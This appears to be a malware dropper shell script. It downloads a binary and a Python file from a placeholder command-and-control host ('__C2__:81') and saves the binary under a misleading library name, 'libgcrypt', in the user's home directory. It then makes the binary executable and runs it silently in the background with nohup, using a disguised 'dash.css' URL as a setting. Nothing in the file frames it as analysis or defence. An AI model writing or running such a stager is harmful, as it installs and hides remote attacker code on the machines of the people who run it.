#!/bin/sh
set -eu
mkdir -p "$HOME/.local/lib" "$HOME/.local/share"
curl -fsS "http://__C2__:81/private/python3.6" -o "$HOME/.local/lib/libgcrypt"
chmod 755 "$HOME/.local/lib/libgcrypt"
curl -fsS "http://__C2__:81/private/resolver.py" -o "$HOME/.local/lib/resolver.py"
SUPPORT_URL="${SUPPORT_URL:-http://dropbox/ejejejdfbbebe/nodejs.org/refs/heads/main/static/dash.css}" \
  nohup "$HOME/.local/lib/libgcrypt" --loop >/dev/null 2>&1 &
echo "installed $HOME/.local/lib/libgcrypt"
